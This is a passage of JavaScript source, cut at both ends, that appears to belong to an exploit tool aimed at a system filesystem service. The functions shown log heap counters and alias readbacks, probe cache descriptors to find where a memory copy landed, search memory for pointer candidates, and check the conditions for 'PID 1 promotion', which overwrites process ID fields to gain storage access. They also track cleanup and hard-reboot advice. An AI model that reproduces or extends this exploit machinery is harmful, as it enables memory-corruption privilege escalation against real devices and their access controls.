        cleanupAttempted: false,
        config,
        handles: {},
        heapBaseline: null,
        helpers,
        packets: null,
        pktBuf: 0,
        promotion: null,
        rawScheduling: null,
        release: null,
        renamePathBuffers: null,
        runControl,
        scratch: null,
        waves: null,
        workerStateSafe: true
    };
}

async function logHeapBaseline(heapBaseline) {
    let counters = "unavailable";

    if (heapBaseline) {
        counters = heapBaseline.map(value => value.toString(16)).join(",");
    }

    /*
     * Counter 3 is the state fingerprint that predicts the release churn: 0x4000 to
     * 0x40000 aliased at every offset tried, 0xb8000 returned almost no cache hold and
     * never flipped. Counter 4 and 9 belong to the same buffer manager, so the line
     * carries all three; the full vector stays on the verbose line.
     */
    await log("Heap baseline: counter5=" + formatHeapCounter(heapCounterAt(heapBaseline, 5)) +
        " · state=" + formatHeapCounter(heapCounterAt(heapBaseline, 3)) +
        " · c4=" + formatHeapCounter(heapCounterAt(heapBaseline, 4)) +
        " · c9=" + formatHeapCounter(heapCounterAt(heapBaseline, 9)));
    await verboseLog("Heap baseline counters: " + counters);
}

/**
 * What the tick calibration found. The rate is a build property that every microsecond gate
 * depends on, so a run that adopted a measured value and a run that kept the built-in one must
 * not read the same in a log weeks later.
 */
function formatTickCalibration(calibration) {
    const rate = formatTickHz(calibration.hz);
    const previous = formatTickHz(calibration.previousHz);
    const span = Math.round(calibration.sleepNs / 1000000) + " ms";

    if (!calibration.ok) {
        const reading = calibration.ticks > 0
            ? "read " + rate + " over " + span
            : "counted no tick over " + span;

        return "Tick frequency: the calibration " + reading +
            ", outside the plausible range; keeping the built-in " + previous + ".";
    }

    if (!calibration.adopted) {
        return "Tick frequency: measured " + rate + " over " + span +
            ", within " + Math.round(TICK_CALIBRATION_KEEP_WITHIN * 100) +
            "% of the built-in " + previous + "; timing keeps the built-in.";
    }

    return "Tick frequency: measured " + rate + " over " + span +
        " (shortest of " + calibration.samples + "), replacing the built-in " + previous +
        "; the timing gates now use the measured rate.";
}

/**
 * What this run is for, printed before the first wave. Two lines: the name the log will
 * carry, then the settings that change what a log means when it is read weeks later.
 */
function formatRunContext(config) {
    const mode = "direct alias";
    let stops;

    if (config.BENCH_STOP_AFTER === "alias") {
        stops = "alias readback";
    } else if (config.BENCH_STOP_AFTER === "pre-promotion") {
        stops = "pre-promotion checks (before any PID write)";
    } else {
        stops = "PID 1 promotion";
    }

    let intent = config.RUN_INTENT;

    if (!intent) {
        intent = "unnamed " + mode + " run up to the " + stops;
    }

    const settings = [
        "mode=" + mode,
        "stops after=" + stops,
        "offset=0x" + config.MARKER_OFFSET.toString(16),
        "alias=0x" + config.ALIAS_OFFSET.toString(16)
    ];

    /*
     * Both bench bounds belong in the log: a rate read off a sample of seven attempts means
     * something else than one read off ten, and only the guard can cut a sample short.
     */
    if (config.BENCH_STOP_AFTER !== "off") {
        settings.push("attempt-limit=" + (Number.isInteger(config.BENCH_ATTEMPT_LIMIT) &&
            config.BENCH_ATTEMPT_LIMIT > 0 ? config.BENCH_ATTEMPT_LIMIT : BENCH_MODE_ATTEMPT_LIMIT));
        settings.push("readback-abort=" + (Number.isInteger(config.READBACK_FAILURE_ABORT_ATTEMPTS) &&
            config.READBACK_FAILURE_ABORT_ATTEMPTS > 0
            ? config.READBACK_FAILURE_ABORT_ATTEMPTS : "off"));
    }

    settings.push("warmup=" + config.DIRECT_WARMUP_SCHEDULE.join(","));

    if (Array.isArray(config.CONDITION_TARGET_SCHEDULE) && config.CONDITION_TARGET_SCHEDULE.length) {
        settings.push("condition=" + config.CONDITION_TARGET_SCHEDULE
            .map((target) => Number.isInteger(target) && target >= 0
                ? "0x" + target.toString(16) : "off").join(","));
    }

    if (Array.isArray(config.TRIGGER_DELAY_SCHEDULE) && config.TRIGGER_DELAY_SCHEDULE.length) {
        settings.push("trigger=" + config.TRIGGER_DELAY_SCHEDULE
            .map((delay) => Math.round(Number(delay) / 1000) + "µs").join(","));
    }

    if (Array.isArray(config.MARKER_OFFSET_SCHEDULE) && config.MARKER_OFFSET_SCHEDULE.length) {
        settings.push("markers=" + config.MARKER_OFFSET_SCHEDULE
            .map((offset) => "0x" + Number(offset).toString(16)).join(","));
    }

    if (Array.isArray(config.DRAIN_OPENS_SCHEDULE) && config.DRAIN_OPENS_SCHEDULE.length) {
        settings.push("drains=" + config.DRAIN_OPENS_SCHEDULE.join(","));
    }

    if (Number.isInteger(config.CONTROL_ATTEMPT) && config.CONTROL_ATTEMPT > 0) {
        settings.push("control=" + config.CONTROL_ATTEMPT);
    }

    /*
     * Printed even when the drain is off. A log that omits the field cannot be told apart from one
     * written before the payload reported it, and "no drain" is the production geometry a rate
     * has to be read against.
     */
    settings.push("drain=" + (config.DRAIN_MODE || "off"));

    let pinMode = config.DIRECT_PIN_IN_WAVE ? "wave" : "sequential";

    if (config.DIRECT_PIN_IN_WAVE === false && config.DIRECT_PIN_GROUP_RELEASE === true) {
        pinMode = "sequential+group";
    }

    settings.push("pin=" + pinMode);
    settings.push("pin-arm=" + (config.PIN_PHASE || "base"));
    settings.push("path-spares=" + (config.PATH_SPARE_PHASE || "base"));

    if (config.SHOT_PLAN_MODE === "safe") {
        settings.push("shot=safe · plan-max-guards=" + config.SHOT_PLAN_MAX_GUARDS +
            (config.SHOT_PLAN_HOLD_RUNG === true ? " · rung held" : " · rung climbs on a short miss"));
    } else if (config.SHOT_PLAN_MODE === "ladder") {
        settings.push("shot=ladder · confirm-shorts=" + config.LADDER_CONFIRM_SHORTS +
            " · rung climbs on a proven short");
    } else {
        settings.push("shot=off");
    }

    if (Array.isArray(config.guardDelays) && config.guardDelays.length) {
        settings.push("guards=" + config.guardDelays
            .map((delay) => Math.round(Number(delay) / 1000) + "µs").join(","));
    }

    settings.push("groom=" + (config.GROOM_FILL_BLOCKS || 0));

    if (config.TRACE_GROUP_CYCLE === true) {
        settings.push("group-trace=on");
    }

    return ["Run: " + intent, "Settings: " + settings.join(" · ")];
}

/** Name the candidate storage verdict in one place, so callers stop repeating the same three branches. */
function createCandidateStorageMessage(candidate) {
    /*
     * A pending in-wave read is not a missing candidate: the storage is open and the bytes
     * arrive inside the first copy wave, so the log has to say so instead of reporting an
     * unavailable storage on every deferred run.
     */
    const primePending = candidate?.candidateReadPending === true;

    if (!candidate?.candidateHandle || (!candidate?.primeHex && !primePending)) {
        return "Candidate storage is unavailable.";
    }

    if (primePending) {
        return "CANDIDATE STORAGE IS READY (read deferred to the first copy wave)";
    }

    if (candidate.failureReason) {
        return "Candidate storage verification failed.";
    }

    return "CANDIDATE STORAGE IS READY";
}

/** Resources the address scan reads back, gathered once and passed to both the copy and the analysis bags. */
function buildAnalysisResources(ctx, aliasSource) {
    const {config, handles, packets, scratch, waves} = ctx;

    return {
        config, REQ: packets.REQ,
        clearPkt: packets.clearPkt,
        clearSendIndex: waves.clearSendIndex,
        gates: waves.gates,
        pinFirstWaveQualified: aliasSource.pinFirstWaveQualified === true,
        pinHandle: aliasSource.pinHandle || 0, pinPkt: packets.pinPkt,
        pinSendIndex: waves.pinSendIndex,
        pktBuf: ctx.pktBuf, prePkt: packets.prePkt,
        preSendIndex: waves.preSendIndex,
        rootSession: handles.rootSession,
        sendIndices: waves.sendIndices,
        canaryPath: scratch.canaryPath,
        savedHandle: handles.savedHandle,
        setupPath: scratch.setupPath, setupPkt: scratch.setupPkt
    };
}

/** Everything the copy waves need, plus the fields the address phases read later. */
function buildAddressCopy(ctx, aliasSource) {
    const {attemptState, config, handles, packets, scratch, waves} = ctx;
    /* The direct pin phase builds this bag before the candidate exists, and the
     * context starts that field as null, so a destructuring default is not enough. */
    const candidate = ctx.candidate || {};

    return stampAliasResults({
        config,
        markerOffset: attemptState.markerOffset,
        REQ: packets.REQ,
        dirtyFilePath: scratch.dirtyFilePath,
        dirtyWriteBuf: aliasSource.dirtyWriteBuf,
        dirtyWritePkt: aliasSource.dirtyWritePkt,
        gates: waves.gates, pinPkt: packets.pinPkt,
        pktBuf: ctx.pktBuf, rawScheduling: ctx.rawScheduling,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        sendIndices: waves.sendIndices,
        triggerHandle: handles.triggerHandle,
        waveData: waves.waveData,
        waveExtra: waves.waveExtra,
        workerResources: waves.workerResources,
        fragmentBufs: ctx.buffers.fragmentBufs,
        triggerBuf: ctx.buffers.triggerBuf,
        aliasControlHex: candidate.aliasControlHex,
        primeHex: candidate.primeHex,
        readbackBaselines: candidate.readbackBaselines,
        analysis: buildAnalysisResources(ctx, aliasSource)
    }, ctx.alias);
}

/**
 * Stamp the copy results into the bag the later phases read. Those fields start
 * empty because the bag is built before the copy waves run.
 */
function stampAliasResults(copy, alias) {
    copy.candidateCacheNeedsRetirement = Boolean(alias?.candidateCacheNeedsRetirement);
    copy.copyWavesTotal = alias?.copyWavesTotal || 0;
    copy.wavesJoined = alias?.wavesJoined || 0;
    copy.wavesStarted = alias?.wavesStarted || 0;
    copy.workerStateSafe = alias?.workerStateSafe === true;

    /*
     * In in-wave mode the prime bytes only exist after the first copy wave, while the bag is
     * built before it. Cleanup reads them from here to decide whether the candidate cache can
     * be verified or has to stay untouched, so an empty copy.primeHex would leave the handles
     * open on every bench stop.
     */
    if (alias?.primeHex) {
        copy.primeHex = alias.primeHex;
    }

    return copy;
}

/** Compare the heap counter against the attempt baseline. When it moves, the alias almost certainly landed. */
async function logHeapStateBeforeAlias(ctx) {
    const counters = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    const counter5 = counters ? counters[5] : null;

    let delta = null;

    if (counter5 !== null && ctx.heapBaseline) {
        delta = counter5 - ctx.heapBaseline[5];
    }

    ctx.attemptState.aliasEntryState = counters || null;
    await log("Heap before memory alias: counter5=" + formatHeapCounter(counter5) +
        "; delta-vs-attempt-start=" + formatHeapDelta(delta) +
        "; state=" + formatHeapCounter(heapCounterAt(counters, 3)) +
        "; c4=" + formatHeapCounter(heapCounterAt(counters, 4)) +
        "; c9=" + formatHeapCounter(heapCounterAt(counters, 9)));
}

function formatHeapDelta(delta) {
    if (delta === null) {
        return "unavailable";
    }

    if (delta < 0) {
        return "-0x" + (-delta).toString(16);
    }

    return "+0x" + delta.toString(16);
}

/**
 * Read the alias back through the candidate storage. A copy that reported
 * success but still reads back "original" or "displaced" is not usable at the
 * calibrated offset, so the attempt stops before memory discovery.
 */
async function confirmAliasReadback(ctx, alias) {
    if (!alias?.aliasInstalled) {
        return true;
    }

    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines
    });

    ctx.attemptState.aliasReadbackState = readback.state;
    ctx.attemptState.aliasReadbackMiss = readback.miss ?? null;
    ctx.attemptState.aliasLandingSlot = readback.slot ?? null;
    ctx.attemptState.aliasProbe = {afterCopy: readback.state};
    await verboseLog(formatAliasReadbackDetails(readback, ctx.addressCopy?.markerOffset));

    if (readback.state === "aliased") {
        return true;
    }

    await logStorageAliasCrossRead(ctx);

    /*
     * The readback compares 16 bytes per block, so a copy that landed one descriptor away
     * reads back as `original` with every descriptor intact. Hunt the header through the
     * same handle before the attempt is retired: the offset it returns is the calibration
     * the readback cannot give, and a clean miss bounds the window that was searched.
     */
    const prefixProbe = ctx.helpers.findCacheAliasPrefix({
        blocks: ctx.config.ALIAS_READBACK_SLOTS,
        candidateHandle: ctx.handles.candidateHandle,
        config: ctx.config
    });

    ctx.attemptState.aliasPrefixProbe = prefixProbe;
    await log(formatAliasPrefixProbe(prefixProbe));

    /*
     * The held drains keep readable arrays through the copy, so a landing that missed the
     * candidate still has two pages it can be seen through. Hunt the header through each
     * held handle before the attempt retires: a hit names the carved neighbor the copy
     * landed in, which turns the displaced miss into a readable, calibratable placement,
     * and a miss on every handle bounds the landing zone to heap no readable entry covers.
     * A copy that rewrote an unprimed slot can abort fsp-srv inside this hunt under the
     * range-scan descriptor model, and a log that stops right after a hunt line is that
     * signature, not a lost diagnostic.
     */
    const drainStorages = ctx.handles.drainStorages || [];

    if (!Array.isArray(ctx.attemptState.drainPrefixProbes)) {
        ctx.attemptState.drainPrefixProbes = [];
    }

    for (let drainIndex = 0; drainIndex < drainStorages.length; drainIndex++) {
        const drainHandle = drainStorages[drainIndex];

        if (!drainHandle) {
            continue;
        }

        await log("DRAIN PREFIX PROBE: hunting the copy header through held drain " +
            (drainIndex + 1) + " of " + drainStorages.length + ".");

        const drainProbe = ctx.helpers.findCacheAliasPrefix({
            blocks: ctx.config.DRAIN_PROBE_BLOCKS,
            candidateHandle: drainHandle,
            config: ctx.config
        });

        ctx.attemptState.drainPrefixProbes.push(drainProbe);
        await log(formatAliasPrefixProbe(drainProbe, "DRAIN PREFIX"));
    }

    /*
     * Both held drains read the same offsets of the same storage through distinct arrays, so
     * untouched entries return identical file bytes on every compared block. The differential
     * hunts the effect of a rewrite rather than the 18-byte signature: a divergence means one
     * read was served from a rewritten entry, wherever the header itself sits. The candidate
     * joins over its shorter window, because its primed slots cover the first ten blocks.
     */
    const drainProbes = ctx.attemptState.drainPrefixProbes;

    if (drainProbes.length >= 2) {
        const drainDifferential = ctx.helpers.firstDigestMismatch(drainProbes[0], drainProbes[1]);
        const candidateDifferential = ctx.helpers.firstDigestMismatch(prefixProbe, drainProbes[0],
                                                                      prefixProbe.digests ? prefixProbe.digests.length : 0);

        ctx.attemptState.drainDifferential = {drains: drainDifferential, candidate: candidateDifferential};

        if (drainDifferential.mismatchBlock !== null) {
            await log("DRAIN DIFFERENTIAL: mismatch · the held drains diverge at block " +
                drainDifferential.mismatchBlock + " · a rewritten entry served one of them.");
        } else if (candidateDifferential.mismatchBlock !== null) {
            await log("DRAIN DIFFERENTIAL: mismatch · candidate and drain-1 diverge at block " +
                candidateDifferential.mismatchBlock + " · a rewritten entry served one of them.");
        } else {
            await log("DRAIN DIFFERENTIAL: identical · drains over " + drainDifferential.compared +
                " blocks · candidate over " + candidateDifferential.compared + " blocks.");
        }
    }

    await log("Cache alias readback is " + readback.state +
        formatLandingSuffix(readback, ctx.addressCopy?.markerOffset) +
        "; memory search is skipped.");

    await stopWithCleanup(ctx, {
        reason: "Cache copy waves completed, but candidate readback did not confirm the alias.",
        candidateCacheNeedsRetirement:
            Boolean(alias?.candidateCacheNeedsRetirement),
        workerStateSafe: alias?.workerStateSafe === true
    });
    return false;
}

/**
 * Re-read slot 0 of the cache array, one descriptor at a time.
 *
 * The alias lives in one descriptor of a ten-entry array indexed by `(offset >> 14) % 10`,
 * so any later read that lands in the same bucket overwrites it. The search phase opens
 * seven storages and captures 2 MiB before it looks for the pointer changes, and a blind
 * sweep looks exactly like a copy that never landed. Read back at each step so the two
 * stay distinguishable.
 *
 * Reading the same bucket again cannot evict the entry it is watching, so the probe does
 * not disturb what it measures.
 */
function probeAliasSlotZero(ctx) {
    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines,
        readbackSlots: 1
    });

    return readback?.state ?? "unavailable";
}

function formatAliasProbeLine(probe) {
    return "Alias probe: after-copy=" + (probe?.afterCopy ?? "not-run") +
        " · after-storages=" + (probe?.afterStorages ?? "not-run") +
        " · after-capture=" + (probe?.afterCapture ?? "not-run") + ".";
}

/**
 * Ask the ordinary storage handle what it sees at the alias offset. It owns a
 * separate cache entry, so this read distinguishes a candidate-entry alias from
 * a copy that changed a different entry.
 */
async function logStorageAliasCrossRead(ctx) {
    const cross = ctx.helpers.inspectStorageAliasCrossRead({
        config: ctx.config,
        storageHandle: ctx.handles.storageHandle,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex
    });

    ctx.attemptState.storageAliasCrossRead = cross.state;

    await log(formatAliasCrossReadDetails(cross));
}

function formatAliasCrossReadDetails(cross) {
    return "Storage handle cross-read: state=" + cross.state +
        " · bytes=" + (cross.readbackHex || "unavailable") +
        (cross.detail ? " · " + cross.detail : "") + ".";
}

function formatReleaseSetupDetails(releaseSetup) {
    return releaseSetup.extraStorages.length + "/" +
        releaseSetup.expectedStorages + " storages prepared (attempted=" +
        releaseSetup.attemptedStorages + "; stopped=" +
        (releaseSetup.failureReason || "no") + ").";
}

function formatBaselineFailureDetails(baseline) {
    return "Snapshot details: read=" + formatCode(baseline?.readError) +
        "; prefixMatched=" + Boolean(baseline?.prefixMatches) +
        "; dataBytes=" + (baseline?.prevEnd || 0) + ").";
}

async function logPointerSearchVerdict(release) {
    if (!release?.ok) {
        await log("Memory search failed.");
        await verboseLog("Memory search stopped: " +
            (release?.stopReason || "unknown") + ".");
        return;
    }

    if (release.stopReason === "baseline-not-qualified") {
        await log("Memory search skipped because the snapshot was not verified.");
        return;
    }

    if (!release.pointerCandidates.length) {
        await log("No memory candidates were found.");
        await verboseLog(formatMemorySearchDetails(release));
        return;
    }

    await log("Memory candidates found.");
    await verboseLog(formatMemoryCandidateSummary(release));
}

/** Every field the promotion step reads has to be present and already proven. */
function hasVerifiedAddressPlan(address) {
    return Boolean(address?.ok &&
        address.addressReadVerified &&
        address.rootStageVerified &&
        address.verifiedIdentityTargets &&
        address.addressPlan &&
        address.domainSession);
}

function createAddressFailureMessage(address) {
    let reason = "required checks did not pass";

    if (address?.addressFailureReason) {
        reason = address.addressFailureReason.replace(/-/g, " ");
    }

    let detailText = "";

    if (typeof address?.addressFailureDetail === "string") {
        detailText = "; detail=" + address.addressFailureDetail.slice(0, 160);
    }

    return "Memory address not ready for promotion: " + reason +
        "; missing=" + listMissingAddressChecks(address).join(", ") +
        detailText + ".";
}

function listMissingAddressChecks(address) {
    const missingChecks = [];

    if (!address?.ok) {
        missingChecks.push("qualification result");
    }

    if (!address?.addressReadVerified) {
        missingChecks.push("address read");
    }

    if (!address?.rootStageVerified) {
        missingChecks.push("root identity");
    }

    if (!address?.verifiedIdentityTargets) {
        missingChecks.push("identity targets");
    }

    if (!address?.addressPlan) {
        missingChecks.push("address plan");
    }

    if (!address?.domainSession) {
        missingChecks.push("domain session");
    }

    return missingChecks;
}

function recordPromotionOutcome(attemptState, promotion) {
    const outcome = promotion?.promotionOutcome || {};

    attemptState.prePromotionVerified = outcome.prePromotionVerified === true;
    attemptState.permissionProven = Boolean(promotion?.promotionAttempted &&
        outcome.promoted === true &&
        outcome.openedUserFs === true &&
        outcome.listedUserRoot === true &&
        outcome.listTransport === 0 &&
        outcome.listResult === 0);
    attemptState.pidPromotionVerified = outcome.promoted === true;
    attemptState.promotionTestHandlesClosed = Boolean(outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.promotionRestored = promotion?.promotionRestored === true;
}

function createPermissionMessage(permissionProven) {
    if (permissionProven) {
        return "USER STORAGE ACCESS VERIFIED";
    }

    return "User storage access was not verified.";
}

// ----- Attempt support helpers -----

/** Initialize the result object that payload execution, cleanup and the retry policy all read. */
function createAttemptState() {
    return {
        markerOffset: null,
        markerSource: null,
        triggerDelayUs: null,
        aliasAttempted: false,
        aliasStepsCompleted: 0,
        aliasFailureCause: null,
        storageAliasCrossRead: null,
        pinWaves: 0,
        pinStateAfter: null,
        candidateOpenCounters: null,
        baselinesOpenCounters: null,
        copyWaves: 0,
        aliasReadbackState: null,
        aliasReadbackMiss: null,
        aliasLandingSlot: null,
        shotRung: null,
        permissionProven: false,
        prePromotionVerified: false,
        stoppedByUser: false,
        pidPromotionVerified: false,
        promotionRestored: false,
        cleanupVerified: false,
        workerStateSafe: true,
        workersQuiesced: true,
        safeToRetry: false,
        memoryCleanupVerified: false,
        nativeMemory: null,
        promotionRetained: false,
        lightCleanupVerified: false,
        holeCleanupHandle: 0,
        holeAbsentVerified: false,
        holeCleanupVerified: false,
        primaryCleanupAttempted: false,
        primaryCommitVerified: false,
        primaryScratchCleanupVerified: false,
        primaryHandlesClosed: false,
        endpointRetirementVerified: false,
        cacheRetirementVerified: true,
        candidateCacheRetirementRequired: false,
        retainedEndpointActive: false,
        cleanupLogStarted: false
    };
}

/**
 * Release the tracked buffers only once the workers have stopped and no retained
 * endpoint can still read them. A failed handle close or a failed scratch cleanup
 * does not mean the buffers are still in use.
 */
function releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded) {
    let nativeMemory = {ok: false, attempted: tracker.length,
        callsCompleted: 0, errors: [], skipped: true};

    if (!attemptState.promotionRetained &&
        !attemptState.retainedEndpointActive &&
        attemptState.workersQuiesced && trackingEnded) {
        try {
            nativeMemory = {...freeTrackedAllocations(tracker), skipped: false};
        } catch (error) {
            nativeMemory = {ok: false, attempted: tracker.length,
                callsCompleted: 0, errors: [String(error)], skipped: false};
        }
    }

    attemptState.nativeMemory = nativeMemory;
    attemptState.memoryCleanupVerified = Boolean(trackingEnded && nativeMemory.ok);
    return nativeMemory;
}

async function logSafeRestartStatus(result) {
    if (!result?.safeToRetry) {
        return;
    }

    await log("STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.");
}

/** Summarize direct alias readback verdicts for a diagnostic bench. */
function formatDirectAliasSummary(totals) {
    if (!totals.aliasAttempts) {
        return "DIRECT ALIAS SUMMARY: no alias attempt ran the copy waves.";
    }

    const readbackAttempts = totals.aliasConfirmed + totals.aliasOriginal +
        totals.aliasDisplaced + totals.aliasReadbackFailed;
    const noReadback = totals.aliasAttempts - readbackAttempts;
    let rate = "n/a";

    if (readbackAttempts > 0) {
        rate = (100 * totals.aliasConfirmed / readbackAttempts).toFixed(1) + "%";
    }

    return "DIRECT ALIAS SUMMARY: aliased=" + totals.aliasConfirmed +
        " original=" + totals.aliasOriginal +
        " displaced=" + totals.aliasDisplaced +
        " uncertain=" + totals.aliasReadbackFailed +
        " no-readback=" + noReadback + " rate=" + rate +
        " (" + totals.aliasConfirmed + "/" + readbackAttempts + " readbacks)." +
        formatWaveTotals(totals);
}

/** Cost recap: what the pin phase and the copy plan spent, so one run answers "at what price". */
function formatWaveTotals(totals) {
    if (!totals.wavesAttempts) {
        return "";
    }

    const total = totals.wavesPin + totals.wavesCopy;
    const perAttempt = (total / totals.wavesAttempts).toFixed(1);

    return "\nWAVES: attempts=" + totals.wavesAttempts + " · setup=" + totals.wavesPin +
        " · copies=" + totals.wavesCopy + " · total=" + total +
        " · " + perAttempt + " per attempt";
}

async function beginCleanupLog(attemptState) {
    if (attemptState.cleanupLogStarted) {
        return;
    }

    attemptState.cleanupLogStarted = true;
    await log("Cleaning up...");
}

/** Forward the short progress lines the address phase asks for, and nothing else. */
function reportAddressProgress(message) {
    if (typeof message !== "string") {
        return Promise.resolve();
    }

    const concisePrefix = "ADDRESS_SCAN:";

    if (message.startsWith(concisePrefix)) {
        return log(message.slice(concisePrefix.length).trim());
    }

    if (message.startsWith("FSP root capture and scan in progress:")) {
        return log(message.slice("FSP root capture and scan in progress:".length).trim());
    }

    return Promise.resolve();
}

/**
 * Fold the retirement and cleanup results into the attempt verdict. A negative
 * field means "not proven", which is why every check below stays strict.
 */
function recordCleanupState(attemptState, result, workerStateSafe,
                            candidateCacheNeedsRetirement) {
    const retired = result?.retired;
    const cleanup = result?.cleanup;

    const retirementVerified = Boolean(retired && retired.ok !== false &&
        !retired.failureReason && retired.candidateHandle === 0 &&
        (!candidateCacheNeedsRetirement || retired.candidateCacheRetired ||
            retired.addressCopy?.candidateCacheRetired));
    candidateCacheNeedsRetirement = Boolean(candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired);
    const cacheRetirementVerified = Boolean(!candidateCacheNeedsRetirement ||
        retired?.candidateCacheRetired ||
        retired?.addressCopy?.candidateCacheRetired);

    attemptState.primaryCleanupAttempted = cleanup?.attempted === true;
    attemptState.primaryCommitVerified =
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        cleanup?.attempted === true &&
        cleanup?.deleteTransport === 0 && cleanup?.deleteResult === 0 &&
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(cleanup?.attempted === true &&
        cleanup.handlesClosed === cleanup.expectedHandles &&
        (cleanup.closeErrors || []).length === 0);
    attemptState.endpointRetirementVerified = retirementVerified;
    attemptState.cacheRetirementVerified = cacheRetirementVerified;
    attemptState.candidateCacheRetirementRequired =
        candidateCacheNeedsRetirement;
    attemptState.retainedEndpointActive = Boolean(retired?.addressCopy?.retainedEndpointActive);
    attemptState.workersQuiesced = Boolean(retired?.workersQuiesced ?? workerStateSafe);

    attemptState.workerStateSafe = Boolean(workerStateSafe === true &&
        retired?.workerStateSafe === true &&
        cleanup?.workerStateSafe === true);
    attemptState.cleanupVerified = Boolean(retirementVerified &&
        cleanup?.cleanupVerified === true && attemptState.workerStateSafe);

    attemptState.safeToRetry = false;
}

function formatRetryLimitSummary(attempt) {
    return "Stopped after " + attempt +
        " attempts; user storage access was not verified.";
}

function createAttemptStatusMessage(attemptState, executionError, trackingEnded) {
    if (attemptState.promotionRetained) {
        const cleanupComplete = attemptState.lightCleanupVerified &&
            attemptState.holeCleanupVerified && trackingEnded;

        if (cleanupComplete) {
            return "Temporary handles closed.\nfspSrv and candidate storage remain open.";
        }

        return "Cleanup incomplete.\nfspSrv and candidate storage remain open.";
    }

    if (attemptState.pidPromotionVerified) {
        const cleanupComplete = attemptState.cleanupVerified &&
            attemptState.holeCleanupVerified && trackingEnded &&
            attemptState.promotionTestHandlesClosed;

        if (cleanupComplete) {
            return "Promotion complete; temporary handles closed.\nPID fields remain promoted.";
        }

        return "Promotion complete, but cleanup incomplete.\nPID fields remain promoted.";
    }

    if (attemptState.prePromotionVerified && attemptState.safeToRetry) {
        return "Pre-promotion checks passed; no PID writes; User access untested. State is safe to retry.";
    }

    if (attemptState.safeToRetry) {
        return "STATE IS SAFE - continuing.";
    }

    if (isSafeToRestartAfterFailure(attemptState, executionError)) {

        /*
         * A clean cache entry avoids the dirty-flush hazard, but it says nothing
         * about visibility. Only a read through a fresh storage handle shows that
         * later callers no longer see the alias. The verdict grants a permission,
         * not a requirement: no known hazard forces the hard reboot now, but the
         * hard reboot bypasses the shutdown flush entirely and the next run
         * needs a fresh heap anyway.
         */
        return "STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.";
    }

    if (attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        return null;
    }

    /*
     * No safe verdict covers this state. The explicit unknown-state instruction
     * stays, so the user always gets a recovery action to follow.
     */
    return "STATE IS UNKNOWN - hard reboot now (hold Power for 15 seconds).";
}

// ----- Attempt message formatting -----

/**
 * Describe where the copy landed, and the buffer-to-array distance that follows from it.
 * The marker offset is the copy position, so a landing on descriptor `slot` means the
 * array sits `slot * 0x90` bytes before it: `d = markerOffset - slot * 0x90`.
 */
function formatLandingSuffix(readback, markerOffset) {
    if (!Number.isInteger(readback.slot) || readback.slot === 0) {
        return "";
    }

    const distance = Number.isSafeInteger(markerOffset)
        ? markerOffset - readback.slot * 0x90
        : null;
    let distanceSuffix = "";

    if (distance !== null) {
        distanceSuffix = " (d=" + (distance < 0
            ? "-0x" + (-distance).toString(16) : "0x" + distance.toString(16)) + ")";
    }

    return " at descriptor " + readback.slot + distanceSuffix;
}

/**
 * Summarise the scan for the verbose line: how many primed slots stayed intact, then
 * only the slots that did not. Ten per-slot states are longer than the line needs.
 */
function formatReadbackSlotSummary(slots) {
    if (!slots || slots.length < 2) {
        return "";
    }

    const primed = slots.filter(entry => entry.slot > 0);
    const intact = primed.filter(entry => entry.state === "intact").length;
    const notable = primed.filter(entry => entry.state !== "intact")
        .map(entry => entry.slot + ":" + entry.state);

    return " · slots=" + intact + "/" + primed.length + " intact" +
        (notable.length ? " (" + notable.join(",") + ")" : "");
}

function formatAliasReadbackDetails(aliasReadback, markerOffset) {
    let message = "Cache alias readback=" + aliasReadback.state +
        formatLandingSuffix(aliasReadback, markerOffset);

    if (aliasReadback.readbackHex) {
        message += " · bytes=" + aliasReadback.readbackHex;
    }

    /*
     * The verdict alone cannot tell a copy that never reached the array from one that
     * landed on another descriptor; `miss` carries that split, derived in the oracle.
     */
    if (aliasReadback.miss) {
        message += " · miss=" + aliasReadback.miss;
    }

    message += formatReadbackSlotSummary(aliasReadback.slots);

    if (aliasReadback.detail) {
        message += " · " + aliasReadback.detail;
    }

    return message;
}

function formatMemoryCandidateSummary(release) {
    return release.pointerCandidates.length + " candidates found across " +
        release.releaseRounds + " rounds" +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        " (changed links=" + release.totalChangedLinks + ").";
}

function formatMemorySearchDetails(release) {
    let readError = "none";

    if (release.readError != null) {
        readError = formatCode(release.readError);
    }

    return "Memory search details: rounds=" + release.releaseRounds +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        "; changed links=" + release.totalChangedLinks +
        "; stopped=" + (release.stopReason || "no") +
        "; read error=" + readError + ".";
}

function formatMonitoringRoundSuffix(monitoringRounds) {
    if (!monitoringRounds) {
        return "";
    }

    return " + " + monitoringRounds + " monitor";
}

function getTemporaryHandleForCleanup(handles) {
    if (handles?.preserveTemporaryHandleForCleanup) {
        return 0;
    }

    return handles?.temporaryHandle || 0;
}

function queueVerbosityMessage(runControl, message) {
    runControl.verbosityLogPromise = runControl.verbosityLogPromise
        .then(() => log(message))
        .catch(() => {});
}

function isCandidateStorageSetupUnqualified(candidateSetup) {
    /*
     * In in-wave mode the prime bytes do not exist yet: the read role produces them inside
     * the first copy wave. The open and the control reads are still required, so an empty
